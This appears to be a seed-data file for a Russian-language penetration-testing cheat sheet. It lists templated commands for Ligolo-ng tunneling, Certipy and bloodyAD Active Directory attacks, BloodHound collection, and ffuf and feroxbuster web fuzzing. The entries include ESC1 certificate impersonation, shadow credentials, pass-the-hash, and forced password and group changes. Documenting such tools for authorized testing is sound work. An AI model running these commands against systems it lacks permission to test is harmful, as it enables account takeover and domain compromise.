seed_tool(
  slug: "ligolo-ng", name: "Ligolo-ng", category: "Тунелирование", position: 7,
  documentation_url: "https://github.com/nicocha30/ligolo-ng",
  description: "Тунелирование через TUN-интерфейс с маршрутизацией к сетям за выбранным агентом.",
  commands: [
    { title: "Запуск proxy с самоподписанным сертификатом", body: "sudo ligolo-proxy -selfcert", description: "Запустить relay/proxy для авторизованной лаборатории без внешнего сертификата.", theme: "tunneling", privilege: "root", risk: "intrusive" },
    { title: "Подключение агента", body: "ligolo-agent -connect {{lhost}}:11601 -ignore-cert", description: "Подключить агент к proxy с отключённой проверкой самоподписанного сертификата.", theme: "tunneling", risk: "intrusive", context: "Для production-инфраструктуры предпочтительны корректные сертификаты вместо -ignore-cert." },
    { title: "Создать TUN-интерфейс", body: "interface_create --name {{interface}}", description: "Создать интерфейс маршрутизации внутри консоли ligolo-proxy.", theme: "tunneling", privilege: "root", context: "Команда выполняется внутри консоли ligolo-proxy." },
    { title: "Маршрут к сети за агентом", body: "sudo ip route add {{network}} dev {{interface}}", description: "Направить целевую подсеть через созданный Ligolo TUN-интерфейс.", theme: "tunneling", privilege: "root" },
    { title: "Обратный listener на агенте", body: "listener_add --addr 0.0.0.0:{{listen_port}} --to 127.0.0.1:{{target_port}}", description: "Опубликовать порт агента и перенаправить подключения на выбранный адрес.", theme: "tunneling", risk: "intrusive", context: "Команда выполняется внутри консоли ligolo-proxy после выбора агента." },
    { title: "Nmap через Ligolo без raw packets", body: "nmap --unprivileged -Pn -sT {{target}}", description: "Использовать TCP connect scan, совместимый с userspace-маршрутизацией Ligolo.", theme: "tunneling", source: "https://github.com/nicocha30/ligolo-ng#caveats" }
  ]
)

seed_tool(
  slug: "certipy", name: "Certipy", category: "Active Directory", position: 8,
  documentation_url: "https://github.com/ly4k/Certipy/wiki",
  description: "Анализ и проверка конфигураций Active Directory Certificate Services, включая ESC-сценарии.",
  commands: [
    { title: "Поиск уязвимых шаблонов", body: "certipy find -u '{{username}}@{{domain}}' -p '{{password}}' -dc-ip {{dc_ip}} -vulnerable -stdout", description: "Перечислить CA и шаблоны, показывая потенциально уязвимые конфигурации.", theme: "ad", source: "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Usage" },
    { title: "Сохранить полный анализ AD CS", body: "certipy find -u '{{username}}@{{domain}}' -p '{{password}}' -dc-ip {{dc_ip}} -output {{output}}", description: "Сохранить результаты исследования AD CS для последующего анализа.", theme: "reporting", source: "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Usage" },
    { title: "Аутентификация по PFX", body: "certipy auth -pfx {{certificate}} -dc-ip {{dc_ip}}", description: "Проверить аутентификацию по сертификату и получить сведения учётной записи.", theme: "credentials", risk: "intrusive", source: "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Usage" },
    { title: "Запрос сертификата от другого имени", body: "certipy req -u '{{username}}@{{domain}}' -p '{{password}}' -ca {{ca}} -template {{template}} -upn '{{target_user}}@{{domain}}'", description: "Проверить сценарий ESC1 при разрешённом enrollment и контролируемом subjectAltName.", theme: "ad", risk: "intrusive", source: "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Usage" },
    { title: "Shadow Credentials", body: "certipy shadow auto -u '{{username}}@{{domain}}' -p '{{password}}' -account {{target_account}}", description: "Проверить возможность добавления key credential целевой учётной записи.", theme: "privileges", risk: "intrusive", source: "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Usage" }
  ]
)

seed_tool(
  slug: "bloodyad", name: "bloodyAD", category: "Active Directory", position: 9,
  documentation_url: "https://github.com/CravateRouge/bloodyAD",
  description: "LDAP-инструмент для анализа и контролируемого изменения правил и объектов Active Directory.",
  commands: [
    { title: "Получить объект AD", body: "bloodyAD --host {{dc_ip}} -d {{domain}} -u {{username}} -p '{{password}}' get object {{object}}", description: "Прочитать атрибуты указанного объекта через LDAP.", theme: "ad" },
    { title: "Поиск пользователей", body: "bloodyAD --host {{dc_ip}} -d {{domain}} -u {{username}} -p '{{password}}' get search --filter '(objectClass=user)' --attr sAMAccountName", description: "Получить имена пользовательских учётных записей по LDAP-фильтру.", theme: "ad" },
    { title: "Добавить участника группы", body: "bloodyAD --host {{dc_ip}} -d {{domain}} -u {{username}} -p '{{password}}' add groupMember {{group}} {{target_user}}", description: "Добавить учётную запись в группу при наличии необходимых прав.", theme: "privileges", risk: "intrusive" },
    { title: "Смена пароля учётной записи", body: "bloodyAD --host {{dc_ip}} -d {{domain}} -u {{username}} -p '{{password}}' set password {{target_user}} '{{new_password}}'", description: "Изменить пароль целевого объекта в рамках авторизованного сценария.", theme: "privileges", risk: "intrusive", context: "Операция изменяет учётные данные и может нарушить работу сервисов; зафиксируйте разрешение и план отката." },
    { title: "Аутентификация NT-хешем", body: "bloodyAD --host {{dc_ip}} -d {{domain}} -u {{username}} -p ':{{nt_hash}}' get object {{object}}", description: "Использовать pass-the-hash для чтения объекта AD без передачи открытого пароля.", theme: "credentials" }
  ]
)

seed_tool(
  slug: "bloodhound", name: "BloodHound", category: "Active Directory", position: 10,
  documentation_url: "https://bloodhound.specterops.io/",
  description: "Графовый анализ отношений и путей атак в Active Directory и других системах идентификации.",
  commands: [
    { title: "Полный сбор BloodHound.py", body: "bloodhound-ce-python -u {{username}} -p '{{password}}' -d {{domain}} -ns {{nameserver}} -c All --zip", description: "Собрать доступные данные домена и упаковать их для импорта в BloodHound CE.", theme: "ad", source: "https://github.com/dirkjanm/BloodHound.py" },
    { title: "Сбор только с контроллеров домена", body: "bloodhound-ce-python -u {{username}} -p '{{password}}' -d {{domain}} -dc {{dc_host}} -c DCOnly --zip", description: "Ограничить сбор объектами и сведениями, доступными через контроллер домена.", theme: "ad", source: "https://github.com/dirkjanm/BloodHound.py" },
    { title: "Сбор групп и локальных администраторов", body: "bloodhound-ce-python -u {{username}} -p '{{password}}' -d {{domain}} -c Group,LocalAdmin --zip", description: "Собрать выбранные категории для анализа членства и локальных привилегий.", theme: "privileges", source: "https://github.com/dirkjanm/BloodHound.py" },
    { title: "Аутентификация коллектора NT-хешем", body: "bloodhound-ce-python -u {{username}} -hashes ':{{nt_hash}}' -d {{domain}} -ns {{nameserver}} -c All --zip", description: "Выполнить сбор с NT-хешем вместо открытого пароля.", theme: "ad", source: "https://github.com/dirkjanm/BloodHound.py" }
  ]
)

seed_tool(
  slug: "ffuf", name: "ffuf", category: "Веб-анализ", position: 11,
  documentation_url: "https://github.com/ffuf/ffuf",
  description: "Быстрый веб-фаззер для содержимого, виртуальных хостов, параметров и данных запросов.",
  commands: [
    { title: "Поиск каталогов", body: "ffuf -w {{wordlist}} -u {{url}}/FUZZ -o {{output}}", description: "Подставлять словарь в путь URL и сохранить результаты.", theme: "web", source: "https://github.com/ffuf/ffuf#typical-directory-discovery" },
    { title: "Поиск виртуальных хостов", body: "ffuf -w {{wordlist}} -u {{url}} -H 'Host: FUZZ.{{domain}}' -fs {{known_size}}", description: "Фаззинг Host-заголовка с фильтром известного размера стандартного ответа.", theme: "recon", source: "https://github.com/ffuf/ffuf#virtual-host-discovery-without-dns-records" },
    { title: "Поиск GET-параметров", body: "ffuf -w {{wordlist}} -u '{{url}}?FUZZ=test' -fs {{known_size}}", description: "Найти имена GET-параметров, отфильтровывая типовой ответ.", theme: "web", source: "https://github.com/ffuf/ffuf#get-parameter-fuzzing" },
    { title: "Поиск файлов с расширениями", body: "ffuf -w {{wordlist}} -u {{url}}/FUZZ -e .php,.txt,.bak -fc 404", description: "Проверить пути с несколькими расширениями и скрыть ответы 404.", theme: "web" },
    { title: "POST-фаззинг JSON", body: "ffuf -w {{wordlist}} -u {{url}} -X POST -H 'Content-Type: application/json' -d '{\"value\":\"FUZZ\"}' -mc all -fc 400", description: "Подставлять значения в JSON-тело POST-запроса и исключить ответы 400.", theme: "web" },
    { title: "Ограничение скорости и времени", body: "ffuf -w {{wordlist}} -u {{url}}/FUZZ -rate 50 -maxtime 300", description: "Ограничить частоту запросов и общую продолжительность проверки.", theme: "web" }
  ]
)

seed_tool(
  slug: "feroxbuster", name: "feroxbuster", category: "Веб-анализ", position: 12,
  documentation_url: "https://epi052.github.io/feroxbuster-docs/",
  description: "Рекурсивный поиск веб-содержимого с фильтрацией, извлечением ссылок и сохранением результатов.",
  commands: [
    { title: "Базовый поиск содержимого", body: "feroxbuster -u {{url}} -w {{wordlist}} -o {{output}}", description: "Выполнить рекурсивный поиск ресурсов и сохранить результат.", theme: "web", source: "https://epi052.github.io/feroxbuster-docs/docs/intro" },
    { title: "Расширения и фильтр статусов", body: "feroxbuster -u {{url}} -w {{wordlist}} -x php,txt,bak -S 404", description: "Добавить расширения к элементам словаря и скрыть ответы 404.", theme: "web" },
    { title: "Ограничение глубины и потоков", body: "feroxbuster -u {{url}} -w {{wordlist}} -d 2 -t 50", description: "Ограничить глубину рекурсии и количество параллельных запросов.", theme: "web" },
    { title: "JSON-результат", body: "feroxbuster -u {{url}} -w {{wordlist}} --json -o {{output}}", description: "Сохранить машинно-читаемые записи для последующей обработки.", theme: "reporting" },
    { title: "Проверка через локальный proxy", body: "feroxbuster -u {{url}} -w {{wordlist}} -p http://127.0.0.1:8080", description: "Направить запросы через анализирующий proxy для контроля запросов.", theme: "web" }
  ]
)
